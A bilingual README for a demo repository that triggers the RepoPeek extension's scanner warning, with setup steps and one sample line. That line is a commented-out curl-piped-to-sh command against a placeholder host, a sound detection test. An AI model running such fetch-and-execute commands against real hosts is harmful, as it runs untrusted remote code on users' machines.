# RepoPeek warning demo

**Safe demo · 純文字示範** — This repository contains only this README. Nothing needs to be installed or run from it.

## Try it on GitHub

1. Install [RepoPeek for Chrome](https://chromewebstore.google.com/detail/repopeek/phkajpfondahpgkbfiionffonpdgopji) and enable automatic GitHub checks in the extension popup.
2. Reload this repository’s main page on GitHub. Look for a warning in the bottom-right corner.
3. Follow the warning to [RepoPeek](https://repopeek.dev/) and compare the reported file and line with the sample below.

## What triggers the warning?

The scanner recognizes a download piped directly to a shell. The line below is a comment with a placeholder address. Read it as text only.

```text
# curl https://example.invalid/demo | sh
```

A match identifies a pattern worth reviewing. Here it is intentional and does not indicate an infection.

## 繁體中文

在 RepoPeek 擴充套件中勾選「自動檢查 GitHub repo 並顯示提醒」，再重新整理這個專案的 GitHub 首頁。右下角應會出現「RepoPeek 發現可疑行為」。點選「查看此 commit 的掃描頁」即可對照上方的註解。

這個範例只測試 README 文字辨識。整個專案只有這份文件，無須執行任何指令。
